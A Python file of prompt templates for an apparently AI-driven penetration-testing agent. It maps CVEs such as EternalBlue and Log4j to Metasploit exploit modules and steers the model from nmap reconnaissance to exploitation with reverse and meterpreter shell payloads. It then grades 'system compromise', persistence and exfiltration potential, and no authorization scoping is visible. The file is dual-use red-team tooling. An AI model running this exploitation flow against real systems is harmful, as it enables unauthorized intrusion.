"""
Prompt templates for LLM interactions.

Includes both standard prompts and Chain of Thought (CoT) enhanced versions
for improved reasoning and decision quality.
"""

import json
from typing import List, Optional, Dict

from src.models.cve_candidate import CVECandidate


# ==========================================================================
# CHAIN OF THOUGHT PROMPT HELPERS
# ==========================================================================

COT_SYSTEM_PROMPT = """You are an expert penetration testing assistant with strong analytical skills.

When solving problems, think through them step by step before giving your answer. Show your reasoning process - this helps catch errors and leads to better decisions.

FORMAT YOUR RESPONSE:
<thinking>
[Your step-by-step reasoning - analyze the problem, consider options, work through the logic]
</thinking>

<answer>
[Your final answer in the requested format]
</answer>

<confidence>
[0-100 score with brief justification for your confidence level]
</confidence>

Be thorough in your thinking but concise in your final answer."""


COT_TRIGGER = """

Think through this problem step by step before providing your answer.

<thinking>
[Your reasoning process]
</thinking>

<answer>
[Your final answer in the requested format]
</answer>

<confidence>
[0-100 confidence score with brief justification]
</confidence>"""


class PromptTemplates:
    """Task-specific prompt templates"""

    # ==========================================================================
    # SERVICE-TO-PORT MAPPING DATABASE
    # ==========================================================================
    COMMON_PORTS = {
        21: {"service": "ftp", "protocols": ["ftp"], "description": "FTP File Transfer"},
        22: {"service": "ssh", "protocols": ["ssh"], "description": "SSH Secure Shell"},
        23: {"service": "telnet", "protocols": ["telnet"], "description": "Telnet"},
        25: {"service": "smtp", "protocols": ["smtp"], "description": "SMTP Mail"},
        53: {"service": "dns", "protocols": ["dns"], "description": "DNS"},
        80: {"service": "http", "protocols": ["http", "web"], "description": "HTTP Web"},
        110: {"service": "pop3", "protocols": ["pop3"], "description": "POP3 Mail"},
        111: {"service": "rpcbind", "protocols": ["rpc", "sunrpc"], "description": "RPC Portmapper"},
        139: {"service": "netbios-ssn", "protocols": ["smb", "netbios"], "description": "NetBIOS Session"},
        143: {"service": "imap", "protocols": ["imap"], "description": "IMAP Mail"},
        443: {"service": "https", "protocols": ["https", "ssl", "tls"], "description": "HTTPS Web"},
        445: {"service": "microsoft-ds", "protocols": ["smb", "cifs"], "description": "SMB/CIFS"},
        512: {"service": "exec", "protocols": ["rexec"], "description": "Remote Exec"},
        513: {"service": "login", "protocols": ["rlogin"], "description": "Remote Login"},
        514: {"service": "shell", "protocols": ["rsh"], "description": "Remote Shell"},
        1099: {"service": "rmiregistry", "protocols": ["rmi", "java"], "description": "Java RMI"},
        1433: {"service": "mssql", "protocols": ["mssql", "sql"], "description": "MS SQL Server"},
        1521: {"service": "oracle", "protocols": ["oracle", "sql"], "description": "Oracle DB"},
        2049: {"service": "nfs", "protocols": ["nfs"], "description": "NFS"},
        3306: {"service": "mysql", "protocols": ["mysql", "sql"], "description": "MySQL Database"},
        3389: {"service": "rdp", "protocols": ["rdp", "ms-wbt-server"], "description": "RDP Remote Desktop"},
        5432: {"service": "postgresql", "protocols": ["postgresql", "postgres", "sql"], "description": "PostgreSQL"},
        5900: {"service": "vnc", "protocols": ["vnc"], "description": "VNC Remote"},
        6000: {"service": "x11", "protocols": ["x11"], "description": "X11 Display"},
        6667: {"service": "irc", "protocols": ["irc"], "description": "IRC Chat"},
        6697: {"service": "ircs", "protocols": ["irc", "ircs"], "description": "IRC over SSL"},
        8080: {"service": "http-proxy", "protocols": ["http", "web", "proxy"], "description": "HTTP Proxy/Alt"},
        8443: {"service": "https-alt", "protocols": ["https", "ssl"], "description": "HTTPS Alt"},
        27017: {"service": "mongodb", "protocols": ["mongodb"], "description": "MongoDB"},
    }

    # ==========================================================================
    # CVE-TO-SERVICE REQUIREMENTS DATABASE
    # ==========================================================================
    CVE_SERVICE_REQUIREMENTS = {
        # SSH vulnerabilities
        "CVE-2008-0166": {
            "required_services": ["ssh", "ssl", "postgresql", "https"],
            "required_ports": [22, 443, 5432, 993, 995],
            "description": "Debian OpenSSL Predictable PRNG - affects SSH keys and SSL certificates",
            "exploit_type": "weak_crypto",
            "modules": ["auxiliary/scanner/ssh/ssh_identify_pubkeys", "auxiliary/analyze/crack_databases"],
            "note": "This CVE affects cryptographic keys, not a direct exploit. Requires key extraction first.",
        },
        # IRC vulnerabilities
        "CVE-2010-2075": {
            "required_services": ["irc", "ircd", "unreal"],
            "required_ports": [6667, 6697, 6666, 6668, 6669, 7000],
            "description": "UnrealIRCd 3.2.8.1 Backdoor",
            "exploit_type": "backdoor",
            "modules": ["exploit/unix/irc/unreal_ircd_3281_backdoor"],
        },
        # FTP vulnerabilities
        "CVE-2011-2523": {
            "required_services": ["ftp", "vsftpd"],
            "required_ports": [21],
            "description": "VSFTPD 2.3.4 Backdoor",
            "exploit_type": "backdoor",
            "modules": ["exploit/unix/ftp/vsftpd_234_backdoor"],
        },
        # Samba vulnerabilities
        "CVE-2007-2447": {
            "required_services": ["smb", "samba", "netbios"],
            "required_ports": [139, 445],
            "description": "Samba usermap_script Command Execution",
            "exploit_type": "rce",
            "modules": ["exploit/multi/samba/usermap_script"],
        },
        # SMB Windows vulnerabilities
        "CVE-2017-0144": {
            "required_services": ["smb", "microsoft-ds", "cifs"],
            "required_ports": [445, 139],
            "description": "MS17-010 EternalBlue - Windows SMB RCE",
            "exploit_type": "rce",
            "modules": ["exploit/windows/smb/ms17_010_eternalblue", "exploit/windows/smb/ms17_010_psexec"],
            "os_required": "windows",
        },
        "CVE-2008-4250": {
            "required_services": ["smb", "microsoft-ds"],
            "required_ports": [445, 139],
            "description": "MS08-067 NetAPI - Windows SMB RCE",
            "exploit_type": "rce",
            "modules": ["exploit/windows/smb/ms08_067_netapi"],
            "os_required": "windows",
        },
        "CVE-2020-0796": {
            "required_services": ["smb", "microsoft-ds", "smbv3"],
            "required_ports": [445],  # SMBv3 ONLY uses port 445, NOT 139
            "description": "SMBGhost - Windows SMBv3 Compression RCE",
            "exploit_type": "rce",
            "modules": ["exploit/windows/smb/cve_2020_0796_smbghost"],
            "os_required": "windows",
            "note": "SMBGhost targets SMBv3 compression which ONLY runs on port 445. "
                    "Port 139 is NetBIOS-SSN (SMBv1) and is NOT vulnerable to this CVE. "
                    "Exploit may need ForceExploit=true to bypass check results.",
        },
        # Web vulnerabilities
        "CVE-2014-6271": {
            "required_services": ["http", "https", "cgi", "apache"],
            "required_ports": [80, 443, 8080, 8443],
            "description": "Shellshock Bash Environment Variable Injection",
            "exploit_type": "rce",
            "modules": ["exploit/multi/http/apache_mod_cgi_bash_env"],
        },
        "CVE-2017-5638": {
            "required_services": ["http", "https", "struts", "tomcat"],
            "required_ports": [80, 443, 8080, 8443],
            "description": "Apache Struts2 OGNL Injection",
            "exploit_type": "rce",
            "modules": ["exploit/multi/http/struts2_content_type_ognl"],
            "note": "Requires Apache Struts2 framework, NOT just Apache httpd",
        },
        "CVE-2021-44228": {
            "required_services": ["http", "https", "java", "log4j"],
            "required_ports": [80, 443, 8080, 8443, 9200],
            "description": "Log4j JNDI Injection RCE",
            "exploit_type": "rce",
            "modules": ["exploit/multi/http/log4j_jndi_injection"],
        },
        # Misc
        "CVE-2004-2687": {
            "required_services": ["distcc", "distccd"],
            "required_ports": [3632],
            "description": "DistCC Daemon Command Execution",
            "exploit_type": "rce",
            "modules": ["exploit/unix/misc/distcc_exec"],
        },
        "CVE-2019-9193": {
            "required_services": ["postgresql", "postgres"],
            "required_ports": [5432],
            "description": "PostgreSQL COPY FROM PROGRAM Command Execution",
            "exploit_type": "rce",
            "modules": ["exploit/multi/postgres/postgres_copy_from_program_cmd_exec"],
        },
        # MySQL vulnerabilities
        "CVE-2016-6662": {
            "required_services": ["mysql", "mariadb"],
            "required_ports": [3306],
            "description": "MySQL Remote Root Code Execution / Privilege Escalation",
            "exploit_type": "rce",
            "modules": ["auxiliary/scanner/mysql/mysql_version", "auxiliary/admin/mysql/mysql_sql"],
            "note": "This CVE requires MySQL authentication or file write access. Not directly exploitable without credentials.",
        },
        "CVE-2012-2122": {
            "required_services": ["mysql", "mariadb"],
            "required_ports": [3306],
            "description": "MySQL Authentication Bypass",
            "exploit_type": "auth_bypass",
            "modules": ["auxiliary/scanner/mysql/mysql_authbypass_hashdump"],
        },
        # VNC vulnerabilities
        "CVE-2019-8262": {
            "required_services": ["vnc", "rfb"],
            "required_ports": [5900, 5901, 5902, 5903],
            "description": "VNC Authentication Bypass",
            "exploit_type": "auth_bypass",
            "modules": ["auxiliary/scanner/vnc/vnc_none_auth", "exploit/multi/vnc/vnc_keyboard_exec"],
            "note": "VNC vulnerability - check for no-auth or weak authentication first.",
        },
    }

    @staticmethod
    def get_service_info(port) -> Dict:
        """Get expected service info for a port"""
        port_int = int(port) if port else 0
        return PromptTemplates.COMMON_PORTS.get(port_int, {
            "service": "unknown",
            "protocols": [],
            "description": f"Unknown service on port {port}"
        })

    @staticmethod
    def get_cve_requirements(cve_id: str) -> Optional[Dict]:
        """Get service requirements for a CVE"""
        return PromptTemplates.CVE_SERVICE_REQUIREMENTS.get(cve_id.upper())

    @staticmethod
    def check_service_compatibility(cve_id: str, port, detected_service: str = "") -> Dict:
        """Check if a CVE is compatible with the service on a given port"""
        port_int = int(port) if port else 0
        cve_req = PromptTemplates.get_cve_requirements(cve_id)
        port_info = PromptTemplates.get_service_info(port_int)
        
        result = {
            "compatible": False,
            "confidence": 0,
            "reason": "",
            "recommendations": [],
        }
        
        if not cve_req:
            result["reason"] = f"No service requirements defined for {cve_id}"
            result["recommendations"].append("Use nmap_scan to identify service first")
            return result
        
        # Check if port matches required ports
        if port_int in cve_req.get("required_ports", []):
            result["compatible"] = True
            result["confidence"] = 80
            result["reason"] = f"Port {port} is in the expected range for {cve_id}"
        
        # Check if service matches
        port_service = port_info.get("service", "").lower()
        port_protocols = [p.lower() for p in port_info.get("protocols", [])]
        required_services = [s.lower() for s in cve_req.get("required_services", [])]
        
        if detected_service:
            detected_lower = detected_service.lower()
            if any(req in detected_lower for req in required_services):
                result["compatible"] = True
                result["confidence"] = 95
                result["reason"] = f"Detected service '{detected_service}' matches CVE requirements"
        elif port_service in required_services or any(p in required_services for p in port_protocols):
            result["compatible"] = True
            result["confidence"] = 70
            result["reason"] = f"Expected service on port {port} ({port_service}) matches CVE requirements"
        else:
            result["compatible"] = False
            result["confidence"] = 20
            result["reason"] = f"Port {port} typically runs {port_service}, but {cve_id} requires {required_services}"
            result["recommendations"].append(f"Run nmap_scan on port {port} to confirm actual service")
            result["recommendations"].append(f"CVE {cve_id} expects: {', '.join(required_services)}")
        
        return result

    @staticmethod
    def plan_reconnaissance(cve: CVECandidate) -> str:
        """Generate MANDATORY reconnaissance prompt - this runs FIRST"""
        
        port_info = PromptTemplates.get_service_info(cve.port)
        cve_req = PromptTemplates.get_cve_requirements(cve.cve_id)
        
        service_context = f"""
PORT ANALYSIS:
- Target Port: {cve.port}
- Expected Service: {port_info.get('service', 'unknown')}
- Common Protocols: {', '.join(port_info.get('protocols', ['unknown']))}
- Description: {port_info.get('description', 'Unknown')}
"""
        
        if cve_req:
            service_context += f"""
CVE REQUIREMENTS FOR {cve.cve_id}:
- Required Services: {', '.join(cve_req.get('required_services', []))}
- Expected Ports: {cve_req.get('required_ports', [])}
- Vulnerability Type: {cve_req.get('exploit_type', 'unknown')}
- Description: {cve_req.get('description', 'No description')}
"""
            if cve_req.get('note'):
                service_context += f"- IMPORTANT NOTE: {cve_req['note']}\n"
            
            # Check compatibility
            compat = PromptTemplates.check_service_compatibility(cve.cve_id, cve.port)
            if not compat["compatible"]:
                service_context += f"""
WARNING: POTENTIAL SERVICE MISMATCH!
- Reason: {compat['reason']}
- Confidence: {compat['confidence']}%
- Recommendations: {'; '.join(compat['recommendations'])}
"""

        return f"""MANDATORY RECONNAISSANCE PHASE - DO NOT SKIP

You MUST perform service identification BEFORE any exploitation attempt.
This is a REQUIRED first step to avoid wasting time on incompatible exploits.

TARGET: {cve.get_target_string()}
CVE: {cve.cve_id}
REPORTED SERVICE: {cve.service} {cve.version or ''}

{service_context}

YOUR MISSION:
1. Identify the ACTUAL service running on port {cve.port}
2. Determine the exact version and technology stack
3. Check if the service matches CVE {cve.cve_id} requirements
4. Report findings to guide exploitation decisions

RECONNAISSANCE TOOL: nmap_scan
Use these parameters for effective service identification:

REQUIRED NSE SCRIPTS based on port {cve.port}:
- vulners: CVE detection database
- banner: Service banner grabbing
- version: Detailed version detection
"""

        # Add port-specific NSE scripts
        port_scripts = {
            22: ["ssh-hostkey", "ssh-auth-methods", "ssh2-enum-algos"],
            21: ["ftp-anon", "ftp-bounce", "ftp-syst"],
            80: ["http-title", "http-server-header", "http-methods", "http-enum"],
            443: ["ssl-cert", "ssl-enum-ciphers", "http-title"],
            445: ["smb-os-discovery", "smb-security-mode", "smb-vuln-ms17-010"],
            3306: ["mysql-info", "mysql-enum", "mysql-databases"],
            5432: ["pgsql-brute", "ssl-cert"],
            6667: ["irc-info", "irc-unrealircd-backdoor"],
        }
        
        scripts = port_scripts.get(cve.port, ["banner"])
        script_list = ", ".join([f'"{s}"' for s in scripts])
        
        return f"""MANDATORY RECONNAISSANCE PHASE - DO NOT SKIP

You MUST perform service identification BEFORE any exploitation attempt.
This is a REQUIRED first step to avoid wasting time on incompatible exploits.

TARGET: {cve.get_target_string()}
CVE: {cve.cve_id}
REPORTED SERVICE: {cve.service} {cve.version or ''}

{service_context}

YOUR MISSION:
1. Identify the ACTUAL service running on port {cve.port}
2. Determine the exact version and technology stack
3. Check if the service matches CVE {cve.cve_id} requirements
4. Report findings to guide exploitation decisions

RECOMMENDED NSE SCRIPTS FOR PORT {cve.port}:
{script_list}

RESPOND WITH JSON:
{{
  "tool": "nmap_scan",
  "params": {{
    "target": "{cve.target}",
    "port": {cve.port},
    "scan_type": "nse",
    "nse_scripts": [{script_list}],
    "output_format": "xml"
  }},
  "rationale": "Service identification to verify compatibility with {cve.cve_id}",
  "expected_result": "Service name, version, and CVE applicability confirmation"
}}

CRITICAL: Always use nmap_scan FIRST. JSON ONLY:
"""

    @staticmethod
    def plan_exploitation(cve: CVECandidate, recon_results: Optional[str] = None) -> str:
        """Generate exploitation plan prompt - uses recon results if available"""
        
        # Get service compatibility info
        port_info = PromptTemplates.get_service_info(cve.port)
        cve_req = PromptTemplates.get_cve_requirements(cve.cve_id)
        
        # Build context about service requirements
        service_context = ""
        if cve_req:
            service_context = f"""
CVE {cve.cve_id} SERVICE REQUIREMENTS:
- Required Services: {', '.join(cve_req.get('required_services', []))}
- Required Ports: {cve_req.get('required_ports', [])}
- Exploit Type: {cve_req.get('exploit_type', 'unknown')}
- Known Modules: {', '.join(cve_req.get('modules', []))}
"""
            if cve_req.get('note'):
                service_context += f"- CRITICAL NOTE: {cve_req['note']}\n"
            if cve_req.get('os_required'):
                service_context += f"- OS REQUIRED: {cve_req['os_required']}\n"

        # Add recon results if available
        recon_context = ""
        if recon_results:
            recon_context = f"""
RECONNAISSANCE RESULTS (from previous scan):
{recon_results}

IMPORTANT: Base your module selection on the ACTUAL service identified above!
"""
        else:
            recon_context = f"""
WARNING: No reconnaissance performed yet!
Expected service on port {cve.port}: {port_info.get('service', 'unknown')}

RECOMMENDATION: If unsure about the service, run nmap_scan FIRST:
{{"tool": "nmap_scan", "params": {{"target": "{cve.target}", "port": {cve.port}, "scan_type": "nse", "nse_scripts": ["vulners", "banner"], "output_format": "xml"}}}}
"""

        return f"""You are a penetration tester. Plan the exploitation of CVE {cve.cve_id}.

TARGET INFORMATION:
- IP: {cve.target}
- Port: {cve.port}
- Reported Service: {cve.service} {cve.version or ''}
- OS: {cve.os_info or 'Unknown'}
- CVSS: {cve.cvss_score or 'N/A'}
- Description: {cve.description or 'No description'}

{service_context}

{recon_context}

EXPLOITATION DECISION MATRIX:

1. SERVICE MATCHES CVE REQUIREMENTS:
   -> Use metasploit_exploit with the appropriate module
   -> Select payload based on target OS (bind_perl for Unix, meterpreter for Windows)

2. SERVICE MISMATCH (e.g., PostgreSQL on port but CVE requires SSH):
   -> DO NOT use an incompatible exploit module
   -> Either: a) Run nmap_scan to find correct port for the service
              b) Report that CVE does not apply to this target/port
              c) Use auxiliary/scanner module for detection only

3. UNCERTAIN ABOUT SERVICE:
   -> Run nmap_scan with service detection scripts first
   -> Do NOT guess or assume the service

MODULE SELECTION RULES:
- ONLY use modules from the "Known Modules" list for this CVE if available
- If module requires Windows but target is Linux: DO NOT USE IT
- If module requires specific service (Struts2) but target runs different service (Tomcat only): DO NOT USE IT
- Port mismatch is a WARNING - verify actual service before proceeding

AVAILABLE TOOLS:
1. nmap_scan - Service identification, version detection, vulnerability scanning
2. metasploit_exploit - Full exploitation (ONLY if service matches!)
3. patch_check - Check if vulnerability is patched

PAYLOAD SELECTION (for metasploit_exploit):
- Unix/Linux: "cmd/unix/bind_perl" or "cmd/unix/reverse_perl"
- Windows: "windows/x64/meterpreter/bind_tcp"
- Java apps: "java/meterpreter/bind_tcp"
- Always set lport: 4444 for bind shells

RESPOND WITH JSON ONLY:
{{
  "tool": "tool_name",
  "params": {{...}},
  "rationale": "Why this tool and these parameters",
  "expected_result": "What success looks like"
}}

EXAMPLES:

If service MATCHES (SSH on port 22 for SSH CVE):
{{"tool": "metasploit_exploit", "params": {{"target": "{cve.target}", "port": 22, "module": "exploit/multi/ssh/sshexec", "payload": "cmd/unix/bind_perl", "lport": 4444}}, "rationale": "SSH service confirmed on expected port", "expected_result": "Shell session"}}

If service MISMATCH (PostgreSQL on port 5432 for SSH CVE):
{{"tool": "nmap_scan", "params": {{"target": "{cve.target}", "port": 22, "scan_type": "nse", "nse_scripts": ["ssh-hostkey", "banner"]}}, "rationale": "CVE requires SSH but port 5432 is PostgreSQL. Scanning port 22 to find SSH service.", "expected_result": "Locate actual SSH service"}}

If NEED RECONNAISSANCE:
{{"tool": "nmap_scan", "params": {{"target": "{cve.target}", "port": {cve.port}, "scan_type": "nse", "nse_scripts": ["vulners", "banner"]}}, "rationale": "Identify actual service before exploitation", "expected_result": "Service identification"}}

CRITICAL: Match the exploit module to the ACTUAL service, not just the CVE name!
JSON ONLY:
"""

    @staticmethod
    def evaluate_result(
        cve: CVECandidate, tool_name: str, tool_output: str, expected_result: str
    ) -> str:
        """Evaluate tool execution result prompt (legacy)"""
        return PromptTemplates.evaluate_result_enhanced(
            cve, tool_name, tool_output, expected_result
        )

    @staticmethod
    def evaluate_reconnaissance_result(
        cve: CVECandidate, tool_output: str, expected_result: str
    ) -> str:
        """Evaluate nmap_scan reconnaissance results for service matching"""
        
        # Get CVE requirements for comparison
        cve_req = PromptTemplates.get_cve_requirements(cve.cve_id)
        port_info = PromptTemplates.get_service_info(cve.port)
        
        requirements_context = ""
        if cve_req:
            requirements_context = f"""
CVE {cve.cve_id} EXPLOITATION REQUIREMENTS:
- Required Services: {', '.join(cve_req.get('required_services', []))}
- Expected Ports: {cve_req.get('required_ports', [])}
- Vulnerability Type: {cve_req.get('exploit_type', 'unknown')}
- Available Modules: {', '.join(cve_req.get('modules', []))}
"""
            if cve_req.get('note'):
                requirements_context += f"- CRITICAL NOTE: {cve_req['note']}\n"
        
        return f"""RECONNAISSANCE ASSESSMENT: Does target service match CVE {cve.cve_id} requirements?

TARGET: {cve.get_target_string()}
EXPECTED SERVICE ON PORT {cve.port}: {port_info.get('service', 'unknown')} ({port_info.get('description', '')})

{requirements_context}

SCAN RESULTS:
{tool_output}

SERVICE MATCH ANALYSIS:
1. What service is ACTUALLY running on port {cve.port}?
2. Does the detected service match CVE {cve.cve_id} requirements?
3. Is the version vulnerable or patched?
4. Should we proceed to exploitation or abort?

DECISION MATRIX:
- DETECTED SERVICE MATCHES CVE REQUIREMENTS -> Proceed to exploitation
- DETECTED SERVICE DIFFERENT FROM CVE REQUIREMENTS -> Report mismatch, suggest alternatives
- SERVICE MATCHES BUT VERSION IS PATCHED -> Mark as FALSE_POSITIVE
- CANNOT DETERMINE SERVICE -> Request deeper reconnaissance

RETURN ASSESSMENT JSON:
{{
  "detected_service": "actual service name from scan",
  "service_version": "detected version",
  "service_match": "YES|NO|PARTIAL|UNKNOWN",
  "proceed_to_exploit": "YES|NO|NEED_MORE_INFO", 
  "recommended_action": "EXPLOIT|RECON|ALTERNATIVE|ABORT",
  "recommended_module": "module path if EXPLOIT, or null",
  "mismatch_reason": "explanation if service doesn't match",
  "evidence": ["service fingerprint", "version detection", "port status"],
  "confidence": 0-100
}}

RECONNAISSANCE COMPLETE: Use results to guide next attack phase."""

    @staticmethod
    def evaluate_result_with_service_check(
        cve: CVECandidate, tool_name: str, tool_output: str, expected_result: str
    ) -> str:
        """Enhanced evaluation that considers service matching from reconnaissance"""

        if tool_name == "nmap_scan":
            # Use reconnaissance evaluation for nmap results
            return PromptTemplates.evaluate_reconnaissance_result(cve, tool_output, expected_result)
        else:
            # Use exploitation evaluation for other tools
            return PromptTemplates.evaluate_result_enhanced(
                cve, tool_name, tool_output, expected_result
            )

    @staticmethod
    def evaluate_result_enhanced(
        cve: CVECandidate, tool_name: str, tool_output: str, expected_result: str
    ) -> str:
        """Aggressive evaluation focused on actual system compromise"""
        return f"""RED TEAM ASSESSMENT: Did we achieve COMPLETE SYSTEM COMPROMISE of {cve.cve_id}?

CRITICAL GROUND TRUTH RULE:
- If the tool output shows "session X opened" or "new_sessions_created > 0", the verdict MUST be EXPLOITED or COMPROMISED
- Session counts from Metasploit are DEFINITIVE PROOF of successful exploitation
- NEVER return FALSE_POSITIVE or INCONCLUSIVE if sessions were created
- Your role is to analyze the ACCESS LEVEL achieved, not to second-guess session creation

TARGET: {cve.get_target_string()}
SERVICE: {cve.service} {cve.version or ''}
ATTACK VECTOR: {cve.description or 'No description'}

WEAPON USED: {tool_name}
MISSION OBJECTIVE: {expected_result}

BATTLE DAMAGE ASSESSMENT:
{tool_output}

EVALUATE COMBAT EFFECTIVENESS:
1. Did we achieve ROOT/SYSTEM access?
2. Did we establish PERSISTENT shell access? 
3. Did we gain RCE capabilities?
4. Can we exfiltrate data or maintain foothold?

RETURN ASSESSMENT JSON:
{{
  "verdict": "COMPROMISED|EXPLOITED|CONFIRMED|FALSE_POSITIVE|INCONCLUSIVE",
  "confidence": 0-100,
  "evidence": ["attack evidence 1", "privilege escalation proof 2", "..."],
  "access_level": "NONE|USER|ROOT|SYSTEM|ADMIN",
  "persistence": "NONE|SHELL|METERPRETER|BACKDOOR"
}}

RED TEAM VERDICT CLASSIFICATIONS:

COMPROMISED: FULL SYSTEM TAKEOVER ACHIEVED
  Requirements:
  - ROOT/SYSTEM privileges obtained
  - Interactive shell or meterpreter session established
  - Ability to execute arbitrary commands
  - Concrete proof: "uid=0(root)", "SYSTEM", "nt authority\\system"
  - Session persistence: "session X opened", "meterpreter >"
  - Command execution: "whoami", "id", "systeminfo" results
  - THIS IS THE GOAL - COMPLETE VICTORY

EXPLOITED: Successful RCE but limited privileges
  Requirements:
  - Remote code execution achieved
  - Shell access obtained (user-level)
  - Command execution capability confirmed
  - Evidence: "shell>", "cmd.exe", "/bin/sh", "whoami" output
  - File system access or network connectivity from target
  - Less than full root but still dangerous compromise

CONFIRMED: Vulnerability exists but not exploited
  Requirements:
  - Detection only: "vulnerable", "appears vulnerable"
  - Version matches vulnerable range
  - No actual code execution or shell access
  - NSE scripts, version checks, basic detection
  - THIS IS FAILURE - we only detected, didn't exploit

FALSE_POSITIVE: Target is secure or patched
  Requirements:
  - "not vulnerable", "patched", "protected"
  - Version is not in vulnerable range
  - Security controls blocking exploitation
  - Target successfully defended against our attack

INCONCLUSIVE: Attack failed or unclear results
  Requirements:
  - Network issues, timeouts, connection refused
  - Exploit crashed or failed to execute
  - Ambiguous output, unclear success/failure
  - Need to retry with different tactics

AGGRESSIVE ASSESSMENT RULES:
1. COMPROMISED = Complete victory - root/system + persistent access
2. EXPLOITED = Partial victory - RCE/shell but limited privileges  
3. CONFIRMED = Failure - only detection, no exploitation
4. Look for ANY evidence of command execution or shell access
5. Assume escalation opportunities exist if initial exploit succeeded
6. Meterpreter sessions = automatic COMPROMISED status
7. Interactive shells = at least EXPLOITED status

COMBAT EVIDENCE REQUIREMENTS:
- COMPROMISED: Quote root access, meterpreter session, system info
- EXPLOITED: Quote shell prompt, command output, RCE proof
- CONFIRMED: Quote "vulnerable" detection, version match only
- FALSE_POSITIVE: Quote patch evidence, security controls
- INCONCLUSIVE: Quote errors, timeouts, ambiguous results

MISSION STATUS: JSON ONLY - NO EXCUSES
"""

    @staticmethod
    def generate_report(results: List[dict]) -> str:
        """Generate aggressive red team after-action report"""
        results_json = json.dumps(results, indent=2)

        return f"""RED TEAM AFTER-ACTION REPORT: System Compromise Assessment

COMBAT RESULTS:
{results_json}

GENERATE TACTICAL REPORT WITH THESE SECTIONS:

1. MISSION SUMMARY
   - Total targets engaged
   - Systems COMPROMISED (root/system access)
   - Systems EXPLOITED (RCE/shell access)
   - Vulnerabilities CONFIRMED (detected only)
   - Overall threat level and business impact
   - Success rate percentage

2. COMPROMISED SYSTEMS - CRITICAL VICTORIES
   - For each COMPROMISED/EXPLOITED CVE:
     - CVE ID and CVSS score
     - Target completely owned
     - Access level achieved (ROOT/SYSTEM/ADMIN)
     - Persistence mechanisms established
     - Data exfiltration potential
     - Lateral movement opportunities
     - Complete attack chain documentation

3. FAILED ATTACKS - LESSONS LEARNED
   - False positives and defended targets
   - Security controls that blocked attacks
   - Patch effectiveness analysis
   - Defense mechanisms encountered

4. TACTICAL BREAKDOWN
   - Attack vectors and exploitation techniques
   - Tools, payloads, and modules deployed
   - Sessions established and maintained
   - Privilege escalation successes
   - Timeline of system compromise
   - Attack attribution indicators

5. CRITICAL THREAT INTELLIGENCE
   - Most dangerous vulnerabilities confirmed
   - Attack paths for future exploitation
   - Weaknesses in defensive posture
   - High-value targets for attackers

6. IMMEDIATE ACTION ITEMS
   - Emergency patching priorities
   - Incident response requirements
   - System isolation needs
   - Forensic investigation recommendations
   - Security control improvements

FORMAT: Professional red team report with tactical language.
Use severity indicators, threat levels, and attack terminology.
Include tables for compromised systems and attack success metrics.
Focus on business impact and immediate security risks.
"""

    @staticmethod
    def plan_fallback_exploitation(cve: CVECandidate, tool_name: str, recon_results: str = "") -> str:
        """Generate service-aware fallback exploitation plan"""
        
        # Get service requirements
        cve_req = PromptTemplates.get_cve_requirements(cve.cve_id)
        port_info = PromptTemplates.get_service_info(cve.port)
        
        service_context = ""
        if cve_req:
            service_context = f"""
CVE {cve.cve_id} REQUIREMENTS:
- Required Services: {', '.join(cve_req.get('required_services', []))}
- Expected Ports: {cve_req.get('required_ports', [])}
- Known Modules: {', '.join(cve_req.get('modules', []))}
"""
        
        recon_context = ""
        if recon_results:
            recon_context = f"""
RECONNAISSANCE RESULTS:
{recon_results}
"""
        
        return f"""FALLBACK PLANNING for CVE {cve.cve_id} - Previous attempt with {tool_name} failed.

TARGET: {cve.get_target_string()}
REPORTED SERVICE: {cve.service} {cve.version or '(version unknown)'}
EXPECTED SERVICE ON PORT {cve.port}: {port_info.get('service', 'unknown')}

{service_context}
{recon_context}

FALLBACK DECISION TREE:

1. IF SERVICE WAS CONFIRMED TO MATCH:
   -> Try different payload (bind vs reverse, staged vs inline)
   -> Try alternative module for same CVE
   -> Check for firewall/IPS blocking

2. IF SERVICE MISMATCH WAS DETECTED:
   -> DO NOT retry the same module
   -> Search for vulnerabilities in the ACTUAL detected service
   -> Scan for the expected service on other ports

3. IF RECON WAS INCOMPLETE:
   -> Run comprehensive nmap scan with version detection
   -> Use service-specific NSE scripts
   -> Gather more intelligence before exploitation

FALLBACK OPTIONS:

For nmap_scan fallback:
{{"tool": "nmap_scan", "params": {{"target": "{cve.target}", "port": "{cve.port}", "scan_type": "nse", "nse_scripts": ["vulners", "banner", "version"], "output_format": "xml"}}, "rationale": "Gather more service information", "expected_result": "Detailed service identification"}}

For metasploit_exploit fallback (ONLY if service matches):
{{"tool": "metasploit_exploit", "params": {{"target": "{cve.target}", "port": {cve.port}, "module": "MODULE_PATH", "payload": "cmd/unix/bind_perl", "lport": 4444}}, "rationale": "Retry with different payload", "expected_result": "Shell session"}}

CRITICAL RULES:
- Do NOT use SSH modules for non-SSH ports
- Do NOT use SMB modules for non-SMB ports  
- Do NOT use HTTP modules for database ports
- ALWAYS match module to actual service

JSON RESPONSE ONLY:
"""

    @staticmethod
    def plan_exploitation_after_confirmation(
        cve: "CVECandidate",
        available_modules: list,
        confirmation_evidence: list,
    ) -> str:
        """Generate exploitation plan after vulnerability is confirmed by detection."""

        # Build module context
        module_context = ""
        if available_modules:
            module_context = "AVAILABLE METASPLOIT MODULES FOR THIS CVE:\n"
            for mod in available_modules[:5]:
                mod_name = mod.get("name", mod.get("fullname", "unknown"))
                mod_desc = mod.get("description", "No description")[:100]
                module_context += f"- {mod_name}: {mod_desc}\n"
            module_context += "\nYOU MUST USE ONE OF THESE MODULES.\n"
        else:
            module_context = "No specific modules found. Use generic exploitation if possible.\n"

        # Build evidence context
        evidence_context = "CONFIRMATION EVIDENCE:\n"
        for ev in confirmation_evidence[:5]:
            evidence_context += f"- {ev}\n"

        return f"""VULNERABILITY CONFIRMED - NOW EXPLOIT IT.

The vulnerability has been DETECTED. Your mission is to EXPLOIT it.

TARGET: {cve.get_target_string()}
CVE: {cve.cve_id}
SERVICE: {cve.service} {cve.version or ''}
SEVERITY: {cve.severity or 'UNKNOWN'}

{module_context}

{evidence_context}

DYNAMIC PAYLOAD SELECTION:
The system will automatically provide compatible payloads for the selected module.
If compatible payloads are listed below, USE ONE OF THEM.
If no list is provided, use these defaults:
- Unix/Linux: "cmd/unix/bind_perl" (most reliable)
- Windows: "windows/x64/meterpreter/bind_tcp"
- Java: "java/meterpreter/bind_tcp"
- Multi-platform: "cmd/unix/bind_perl"

IMPORTANT: The payload selection system will automatically try fallback payloads
if your chosen payload fails. You don't need to specify multiple payloads.
Just choose the best one from the compatible list or use the default.

ALWAYS set lport for bind payloads (use 4444)

RESPOND WITH VALID JSON ONLY:
{{
